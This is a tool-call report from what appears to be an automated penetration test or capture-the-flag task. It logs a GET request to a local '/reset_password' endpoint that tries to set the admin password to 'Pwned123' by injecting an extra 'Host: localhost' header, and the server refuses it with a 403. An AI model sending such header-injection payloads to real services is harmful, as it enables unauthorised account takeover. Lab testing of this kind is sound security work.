# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2
- **Identifier**: reset_password_host_localhost
- **Call ID**: 3KYufOeXptSacemfWCIMc7XllKx

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: '\nHost: localhost:32807\n'
https: auto
method: GET
query-params: username=admin&newpassword=Pwned123
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32807/reset_password
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32807/reset_password)
[info] request packet (247 bytes):
GET /reset_password?username=admin&newpassword=Pwned123 HTTP/1.1
Host: 127.0.0.1:32807
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
\nHost: localhost:32807\n


[info] remote 127.0.0.1:32807 is open
[info] dns: 100ns, connect: 220.103µs, server: 2.18832ms, total: 12.961718ms
[info] response: HTTP/1.1 403 FORBIDDEN (body size: 12)
[info] request packet [size:247] saved to /home/djx/yakit-projects/temp/http-request-1323811255.txt
[info] response packet [size:192] saved to /home/djx/yakit-projects/temp/http-response-1245975341.txt
[info] response packet (192 bytes):
HTTP/1.1 403 FORBIDDEN
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Tue, 08 Dec 2026 19:28:44 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 12

Unauthorized
``````````

## STDERR

(empty)
